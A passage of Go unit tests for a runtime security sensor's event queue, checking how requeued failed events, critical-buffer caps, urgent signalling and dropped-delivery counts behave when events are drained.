	s.RequeueFailed([]models.RuntimeEvent{
		{ID: "old1", PID: 10, Severity: models.SeverityCritical},
		{ID: "old2", PID: 11, Severity: models.SeverityCritical},
	})
	select {
	case <-s.UrgentNotify():
		t.Fatal("RequeueFailed signaled urgent")
	default:
	}
	if s.HasPendingUrgent() {
		t.Fatal("displaced fresh critical events still pending")
	}
	if got := s.Status().DeliveryDropped; got != 2 {
		t.Errorf("DeliveryDropped = %d, want 2", got)
	}
	events := s.DrainEvents()
	if len(events) != 2 || events[0].ID != "old1" || events[1].ID != "old2" {
		t.Fatalf("drained events = %+v, want old1 old2", events)
	}
	if s.HasPendingUrgent() {
		t.Fatal("pending urgent not cleared after drain")
	}
}

func TestSensorRequeueFailedPartialFreshDisplacement(t *testing.T) {
	s := NewSensor(SensorOptions{MaxCriticalBuffer: 3})
	s.Enqueue(models.RuntimeEvent{ID: "fresh1", PID: 1, Severity: models.SeverityCritical})
	s.Enqueue(models.RuntimeEvent{ID: "fresh2", PID: 2, Severity: models.SeverityCritical})
	<-s.UrgentNotify()
	s.RequeueFailed([]models.RuntimeEvent{{ID: "old1", PID: 10, Severity: models.SeverityCritical}})
	select {
	case <-s.UrgentNotify():
		t.Fatal("RequeueFailed signaled urgent")
	default:
	}
	if !s.HasPendingUrgent() {
		t.Fatal("remaining fresh critical events should stay pending")
	}
	if got := s.Status().DeliveryDropped; got != 0 {
		t.Errorf("DeliveryDropped = %d, want 0", got)
	}
	events := s.DrainEvents()
	if len(events) != 3 || events[0].ID != "old1" || events[1].ID != "fresh1" || events[2].ID != "fresh2" {
		t.Fatalf("drained events = %+v, want old1 fresh1 fresh2", events)
	}
	if s.HasPendingUrgent() {
		t.Fatal("pending urgent not cleared after drain")
	}
}

func TestSensorRequeueFailedCapsBuffers(t *testing.T) {
	s := NewSensor(SensorOptions{MaxBuffer: 2, MaxCriticalBuffer: 1})
	s.Enqueue(models.RuntimeEvent{ID: "norm_buffered", PID: 1})
	s.Enqueue(models.RuntimeEvent{ID: "norm_buffered2", PID: 2})
	s.RequeueFailed([]models.RuntimeEvent{
		{ID: "failed_n1", PID: 10},
		{ID: "failed_n2", PID: 11},
	})
	if got := s.Status().DeliveryDropped; got != 2 {
		t.Errorf("normal cap DeliveryDropped = %d, want 2", got)
	}
	events := s.DrainEvents()
	if len(events) != 2 || events[0].ID != "failed_n1" || events[1].ID != "failed_n2" {
		t.Fatalf("drained normal events = %+v", events)
	}

	s2 := NewSensor(SensorOptions{MaxCriticalBuffer: 1})
	s2.RequeueFailed([]models.RuntimeEvent{
		{ID: "fc1", PID: 20, Severity: models.SeverityCritical},
		{ID: "fc2", PID: 21, Severity: models.SeverityCritical},
		{ID: "fc3", PID: 22, Severity: models.SeverityCritical},
	})
	if got := s2.Status().DeliveryDropped; got != 2 {
		t.Errorf("critical cap DeliveryDropped = %d, want 2", got)
	}
	if s2.HasPendingUrgent() {
		t.Fatal("requeued failed critical events must not be fresh urgent")
	}
	events = s2.DrainEvents()
	if len(events) != 1 || events[0].ID != "fc1" {
		t.Fatalf("drained critical events = %+v, want fc1", events)
	}
}
